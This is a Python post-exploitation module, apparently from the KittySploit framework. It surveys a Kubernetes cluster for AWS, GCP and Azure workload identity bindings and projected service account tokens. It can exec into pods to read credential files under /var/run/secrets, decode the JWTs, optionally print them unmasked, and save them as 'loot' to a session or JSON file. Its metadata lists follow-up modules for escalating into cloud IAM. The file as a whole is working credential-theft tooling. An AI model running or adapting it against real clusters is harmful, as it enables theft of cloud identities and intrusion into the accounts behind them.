#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Harvest projected service account tokens and cloud workload identity bindings."""

from __future__ import annotations

import json
from typing import Any, Dict, List, Optional

from kittysploit import *
from lib.protocols.kubernetes.kubernetes_session_mixin import KubernetesSessionMixin

SA_CLOUD_ANNOTATIONS = (
    ("aws", "eks.amazonaws.com/role-arn"),
    ("aws_legacy", "iam.amazonaws.com/role"),
    ("gcp", "iam.gke.io/gcp-service-account"),
    ("azure_client", "azure.workload.identity/client-id"),
    ("azure_tenant", "azure.workload.identity/tenant-id"),
)

CLOUD_TOKEN_PATHS = {
    "aws": [
        "/var/run/secrets/eks.amazonaws.com/serviceaccount/token",
        "/var/run/secrets/amazonaws.com/serviceaccount/token",
    ],
    "azure": ["/var/run/secrets/azure/tokens/azure-identity-token"],
    "gcp": ["/var/run/secrets/kubernetes.io/serviceaccount/token"],
}

class Module(Post, KubernetesSessionMixin):
    __info__ = {
        "name": "Kubernetes Workload Identity Harvest",
        "description": (
            "Survey pods and service accounts for projected token volumes (audiences) "
            "and AWS/GCP/Azure workload identity annotations; optional in-pod token read via exec."
        ),
        "author": "KittySploit Team",
        "version": "1.0.0",
        "session_type": SessionType.KUBERNETES,
        "tags": ["kubernetes", "k8s", "cloud", "gather", "workload-identity", "tokens"],
        "references": [
            "https://kubernetes.io/docs/concepts/security/service-accounts/#serviceaccount-token-secrets",
            "https://docs.aws.amazon.com/eks/latest/userguide/iam-roles-for-service-accounts.html",
            "https://cloud.google.com/kubernetes-engine/docs/how-to/workload-identity",
            "https://learn.microsoft.com/azure/aks/workload-identity-overview",
        ],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "produces": ["credentials", "cloud_identity"],
            "chain": {
                "consumes_capabilities": ["cloud_identity", "k8s_pods"],
                "suggested_followups": [
                    "post/kubernetes/manage/exec_pod",
                    "post/gcp/gather/metadata_sa",
                    "post/aws/gather/iam_role_chain",
                    "post/azure/gather/managed_identity_surface",
                ],
            },
        },
    }

    namespace = OptString("", "Namespace (empty = session default)", False)
    all_namespaces = OptBool(False, "Scan pods across all namespaces", False)
    pod_name = OptString("", "Optional pod to exec-read tokens from", False)
    container = OptString("", "Container for exec (optional)", False)
    exec_read_tokens = OptBool(
        False,
        "Exec into pod(s) and read known cloud token paths (requires pods/exec)",
        False,
    )
    max_exec_pods = OptInteger(3, "Max pods to exec when pod_name is empty", False)
    masked_loot = OptBool(True, "Mask JWT bodies in console output", False)
    export_json = OptString("", "Optional output JSON file", False)
    store_results = OptBool(True, "Store report in session.data['workload_identity']", False)

    def check(self):
        try:
            self.open_kubernetes()
            return True
        except Exception as exc:
            print_error(str(exc))
            return False

    @staticmethod
    def _projected_tokens_from_pod(pod: Dict[str, Any]) -> List[Dict[str, Any]]:
        spec = pod.get("spec") or {}
        meta = pod.get("metadata") or {}
        rows: List[Dict[str, Any]] = []
        for vol in spec.get("volumes") or []:
            projected = vol.get("projected") or {}
            for src in projected.get("sources") or []:
                sat = src.get("serviceAccountToken")
                if not isinstance(sat, dict):
                    continue
                rows.append(
                    {
                        "pod": meta.get("name"),
                        "namespace": meta.get("namespace"),
                        "volume": vol.get("name"),
                        "path": sat.get("path") or "token",
                        "audience": sat.get("audience") or "api",
                        "expiration_seconds": sat.get("expirationSeconds"),
                        "cloud_hint": _audience_cloud_hint(str(sat.get("audience") or "")),
                    }
                )
        return rows

    @staticmethod
    def _cloud_annotations(annotations: Optional[Dict[str, str]]) -> Dict[str, str]:
        out = {}
        ann = annotations or {}
        for cloud, key in SA_CLOUD_ANNOTATIONS:
            val = str(ann.get(key) or "").strip()
            if val:
                out[cloud] = val
        return out

    @staticmethod
    def _jwt_preview(token: str) -> Dict[str, Any]:
        parts = (token or "").split(".")
        if len(parts) < 2:
            return {}
        import base64

        payload = parts[1]
        pad = "=" * (-len(payload) % 4)
        try:
            raw = base64.urlsafe_b64decode(payload + pad).decode("utf-8", errors="replace")
            data = json.loads(raw)
        except Exception:
            return {}
        aud = data.get("aud")
        return {
            "iss": data.get("iss"),
            "sub": data.get("sub"),
            "aud": aud,
            "exp": data.get("exp"),
            "kubernetes_io": (data.get("kubernetes.io") or {}),
        }

    def _mask_token(self, token: str) -> str:
        if not bool(self.masked_loot):
            return token
        if len(token) <= 24:
            return "[redacted]"
        return f"{token[:12]}...{token[-8:]} (len={len(token)})"

    def _exec_read_paths(
        self,
        client,
        pod: str,
        ns: str,
        container: str,
        paths: List[str],
    ) -> List[Dict[str, Any]]:
        loot: List[Dict[str, Any]] = []
        for path in paths:
            cmd = ["cat", path]
            result = client.exec_command(pod, cmd, namespace=ns, container=container or "")
            if not result.success:
                continue
            raw_out = result.stdout or ""
            body = raw_out.decode("utf-8", errors="replace").strip() if isinstance(raw_out, bytes) else str(raw_out).strip()
            if not body or "No such file" in body:
                continue
            entry = {
                "pod": pod,
                "namespace": ns,
                "path": path,
                "token_preview": self._mask_token(body),
                "jwt": self._jwt_preview(body),
            }
            if not bool(self.masked_loot):
                entry["token"] = body
            loot.append(entry)
        return loot

    def run(self):
        client = self.open_kubernetes()
        ns = self.k8s_namespace(str(self.namespace or ""))
        all_ns = bool(self.all_namespaces)

        print_info("=" * 80)
        print_status("Workload identity harvest — projected tokens & cloud SA bindings")

        sa_by_ns: Dict[str, Dict[str, Dict[str, str]]] = {}
        sa_result = client.list_service_accounts(ns) if not all_ns else None
        if all_ns:
            ns_list = client.list_namespaces()
            if ns_list.ok:
                for item in (ns_list.body or {}).get("items") or []:
                    n = (item.get("metadata") or {}).get("name")
                    if not n:
                        continue
                    res = client.list_service_accounts(n)
                    if res.ok:
                        sa_by_ns[n] = _index_service_accounts(res.body)
        elif sa_result and sa_result.ok:
            sa_by_ns[ns] = _index_service_accounts(sa_result.body)

        cloud_sas: List[Dict[str, Any]] = []
        for namespace, mapping in sa_by_ns.items():
            for sa_name, clouds in mapping.items():
                if clouds:
                    cloud_sas.append({"namespace": namespace, "service_account": sa_name, **clouds})

        if cloud_sas:
            print_success(f"ServiceAccounts with cloud workload identity: {len(cloud_sas)}")
            for row in cloud_sas[:25]:
                bits = [f"{k}={v}" for k, v in row.items() if k not in ("namespace", "service_account")]
                print_info(f"  {row['namespace']}/{row['service_account']}: {', '.join(bits)}")
        else:
            print_info("No cloud workload-identity annotations on listed service accounts")

        pod_result = client.list_pods(namespace=ns, all_namespaces=all_ns)
        if not pod_result.ok:
            print_error(pod_result.error or f"HTTP {pod_result.status_code}")
            return False

        projected: List[Dict[str, Any]] = []
        pods_for_exec: List[Dict[str, str]] = []
        for item in (pod_result.body or {}).get("items") or []:
            meta = item.get("metadata") or {}
            spec = item.get("spec") or {}
            pod_ns = meta.get("namespace") or ns
            pod_name = meta.get("name") or ""
            sa = spec.get("serviceAccountName") or spec.get("serviceAccount") or "default"
            clouds = (sa_by_ns.get(pod_ns) or {}).get(sa) or {}
            rows = self._projected_tokens_from_pod(item)
            for row in rows:
                row["service_account"] = sa
                row["cloud_sa"] = clouds
                projected.append(row)
            if clouds or rows:
                pods_for_exec.append({"namespace": pod_ns, "name": pod_name, "sa": sa})

        if projected:
            print_success(f"Projected serviceAccountToken volumes: {len(projected)}")
            for row in projected[:30]:
                print_warning(
                    f"  {row['namespace']}/{row['pod']} vol={row['volume']} "
                    f"audience={row['audience']} path={row['path']} "
                    f"hint={row.get('cloud_hint') or '-'}"
                )
        else:
            print_info("No projected serviceAccountToken volumes found on listed pods")

        exec_loot: List[Dict[str, Any]] = []
        if bool(self.exec_read_tokens):
            target = str(self.pod_name or "").strip()
            if target:
                paths = _paths_for_cloud_hints(projected, target, ns if not all_ns else "")
                paths = paths or _default_token_paths()
                exec_loot.extend(
                    self._exec_read_paths(
                        client,
                        target,
                        self.k8s_namespace(str(self.namespace or "")),
                        str(self.container or ""),
                        paths,
                    )
                )
            else:
                limit = max(1, int(self.max_exec_pods or 3))
                for row in pods_for_exec[:limit]:
                    paths = _default_token_paths()
                    exec_loot.extend(
                        self._exec_read_paths(
                            client,
                            row["name"],
                            row["namespace"],
                            str(self.container or ""),
                            paths,
                        )
                    )
            if exec_loot:
                print_success(f"Exec token reads: {len(exec_loot)} file(s)")
                for item in exec_loot:
                    jwt = item.get("jwt") or {}
                    aud = jwt.get("aud")
                    print_warning(
                        f"  {item['namespace']}/{item['pod']} {item['path']} "
                        f"aud={aud} sub={jwt.get('sub', '')[:60]}"
                    )
            else:
                print_warning("exec_read_tokens enabled — no token files read (check pods/exec RBAC)")

        report = {
            "namespace": None if all_ns else ns,
            "cloud_service_accounts": cloud_sas,
            "projected_tokens": projected,
            "exec_loot": exec_loot,
        }

        if bool(self.store_results):
            session = self._resolve_session()
            if session:
                data = session.data if isinstance(session.data, dict) else {}
                data["workload_identity"] = report
                session.data = data

        out = str(self.export_json or "").strip()
        if out:
            try:
                with open(out, "w", encoding="utf-8") as handle:
                    json.dump(report, handle, indent=2)
                print_success(f"Exported to {out}")
            except OSError as exc:
                print_error(f"Export failed: {exc}")

        return True


def _audience_cloud_hint(audience: str) -> str:
    low = audience.lower()
    if "amazonaws" in low or "sts" in low or "aws" in low:
        return "aws"
    if "api://azure" in low or "azure" in low:
        return "azure"
    if "googleapis" in low or "gcp" in low:
        return "gcp"
    return ""


def _index_service_accounts(body: Optional[Dict[str, Any]]) -> Dict[str, Dict[str, str]]:
    mapping: Dict[str, Dict[str, str]] = {}
    for item in (body or {}).get("items") or []:
        meta = item.get("metadata") or {}
        name = meta.get("name") or ""
        if not name:
            continue
        clouds = {}
        ann = meta.get("annotations") or {}
        for cloud, key in SA_CLOUD_ANNOTATIONS:
            val = str(ann.get(key) or "").strip()
            if val:
                clouds[cloud if cloud != "aws_legacy" else "aws"] = val
        if clouds:
            mapping[name] = clouds
    return mapping


def _default_token_paths() -> List[str]:
    paths: List[str] = []
    for group in CLOUD_TOKEN_PATHS.values():
        paths.extend(group)
    return list(dict.fromkeys(paths))


def _paths_for_cloud_hints(
    projected: List[Dict[str, Any]],
    pod_name: str,
    namespace: str,
) -> List[str]:
    paths: List[str] = []
    for row in projected:
        if row.get("pod") != pod_name:
            continue
        if namespace and row.get("namespace") != namespace:
            continue
        mount_path = f"/var/run/secrets/{row.get('volume', 'token')}/{row.get('path', 'token')}"
        paths.append(mount_path)
    return paths